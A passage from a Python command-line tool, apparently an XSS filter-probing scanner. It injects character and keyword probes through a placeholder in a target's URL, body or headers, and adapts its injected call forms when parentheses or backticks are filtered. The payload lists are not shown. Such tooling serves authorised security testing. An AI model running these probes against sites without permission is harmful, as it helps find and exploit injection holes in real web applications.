        if args.data_urlencoded
        else "raw"
    )

    if not (
        PLACEHOLDER in spec.url
        or (spec.data is not None and PLACEHOLDER in spec.data)
        or any(PLACEHOLDER in v for v in spec.headers.values())
    ):
        print(f"Error: {PLACEHOLDER} must appear in --url, --data, or a -H header")
        print(f'Example: --url="https://example.com/search?q={PLACEHOLDER}"')
        print(
            f'         --url="https://example.com/comment" '
            f'--data="name={PLACEHOLDER}&msg=x"'
        )
        return

    if args.isolate:
        isolate_probe(spec, body_encode=body_encode)
        return

    if args.lenprobe:
        lenprobe(spec, body_encode=body_encode)
        return

    if args.fmtgate:
        fmtgate_probe(spec, body_encode=body_encode)
        return

    if args.wordgate:
        wordgate_probe(spec, body_encode=body_encode)
        return

    kw_items = keyword_items() if args.probe2 else []
    if kw_items and not parens_ok(spec, body_encode):
        if tick_ok(spec, body_encode):
            print("[*] parens encoded/removed -> gen_* probes use `1` call form")
            kw_items = _tick_call_variants(kw_items)
        else:
            print(
                "[*] parens AND backtick dead -> gen_* shape probes drop the call (feature-only)"
            )
            kw_items = _bare_call_variants(kw_items)

    print("=" * 80)
    print("Send Payloads")
    print(f"Target: {spec.method} {spec.url}")
    if spec.data is not None:
        print(f"Body template: {spec.data} ({spec.content_type})")
    if spec.headers:
        print(
            "Headers: "
            + ", ".join(f"{k}={v[:40]}" for k, v in spec.headers.items())
        )
    print(f"Date: {datetime.now().isoformat()}")
    print(f"Characters: {', '.join(name for name, _ in CHARACTERS)}")
    if args.probe2:
        print(f"Keywords:  {', '.join(name for name, _ in kw_items)}")
    print("=" * 80)
    print()

    if args.probe2 and not args.render:
        # Character & keyword probes (and the inert ctx marker) are
        # independent — run concurrently, each thread's stdout captured and
        # replayed in the original order (mirrors the verifier's
        # workers=1-when-render rule).
        outputs: dict[int, str] = {}
        with ThreadPoolExecutor(
            max_workers=3 if args.ctxprobe else 2
        ) as ex:
            futs = {
                ex.submit(
                    _captured,
                    send_probe,
                    spec,
                    CHARACTERS,
                    "xss",
                    "Characters",
                    False,
                    body_encode,
                ): 0,
                ex.submit(
                    _captured,
                    send_probe,
                    spec,
                    kw_items,
                    "xss_keywords",
                    "Keywords",
                    False,
                    body_encode,
                ): 1,
            }
            if args.ctxprobe:
                futs[ex.submit(_captured, send_ctx_probe, spec)] = 2
            for fut, slot in futs.items():
                try:
                    outputs[slot] = fut.result()
                except Exception as e:
                    outputs[slot] = f"[PROBE_ERROR] {e}\n"
        for slot in sorted(outputs):
            sys.stdout.write(outputs[slot])
    else:
        send_probe(
            spec,
            CHARACTERS,
            "xss",
            "Characters",
            render=args.render,
            body_encode=body_encode,
        )
        if args.probe2:
            send_probe(
                spec,
                kw_items,
                "xss_keywords",
                "Keywords",
                render=args.render,
                body_encode=body_encode,
            )
        if args.ctxprobe:
            send_ctx_probe(spec)


if __name__ == "__main__":
    main()
